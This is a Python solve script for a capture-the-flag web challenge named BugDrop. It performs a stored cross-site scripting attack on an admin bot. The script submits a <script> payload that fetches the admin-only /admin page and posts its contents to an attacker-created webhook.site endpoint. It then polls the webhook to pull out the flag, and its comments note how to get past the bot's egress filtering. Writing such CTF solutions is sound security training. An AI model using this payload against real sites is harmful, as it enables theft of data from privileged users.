#!/usr/bin/env python3
"""BugDrop (MetaCTF Web) — stored XSS against an admin bot.

Chain
-----
1. Submit a bug report whose body contains a <script> payload.
2. An admin bot (headless browser) refreshes /tickets every ~30s and renders
   report bodies unsanitized, executing the script with admin privileges.
3. The payload fetches /admin (admin-only; the flag lives in "Instance Key")
   and exfiltrates the page to an attacker-controlled webhook.
4. Poll the webhook for the ADMIN= content and extract MetaCTF{...}.

Notes
-----
- document.cookie is empty -> the admin session cookie is HttpOnly; the flag is
  on the /admin page, not in the cookie.
- The bot's egress blocks ngrok-free.app but allows webhook.site.
"""
import argparse
import re
import time
import urllib.request
import urllib.parse
import json

import requests


def create_webhook() -> str:
    """Create a webhook.site token and return its uuid."""
    req = urllib.request.Request(
        "https://webhook.site/token",
        data=json.dumps({"default_status": 200, "default_content": "ok"}).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=20) as resp:
        return json.load(resp)["uuid"]


def solve(target):
    base = target.rstrip("/")
    token = create_webhook()
    wh = f"https://webhook.site/{token}"
    print(f"[*] webhook: {wh}")

    payload = (
        "<script>fetch('/admin').then(r=>r.text())"
        f".then(t=>fetch('{wh}',{{method:'POST',mode:'no-cors',body:'ADMIN='+t}}))"
        "</script>"
    )

    r = requests.post(base + "/submit", data={"body": payload}, timeout=15)
    print("[*] submitted:", "Report received" in r.text)

    flag = None
    for _ in range(12):  # poll ~12 * 10s = up to 2 min
        time.sleep(10)
        try:
            with urllib.request.urlopen(f"https://webhook.site/token/{token}/requests", timeout=20) as resp:
                data = json.load(resp)
        except Exception:
            continue
        for req in data.get("data", []):
            content = req.get("content", "") or ""
            if content.startswith("ADMIN="):
                m = re.search(r"MetaCTF\{[^}]+\}|SkillBit\{[^}]+\}|flag\{[^}]+\}", content)
                if m:
                    flag = m.group(0)
                    break
        if flag:
            break

    if not flag:
        raise SystemExit("[-] no flag captured")
    print(f"[+] FLAG: {flag}")
    return flag


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("--target", default="http://6s67t2co.chals.mctf.io/")
    args = p.parse_args()
    solve(args.target)
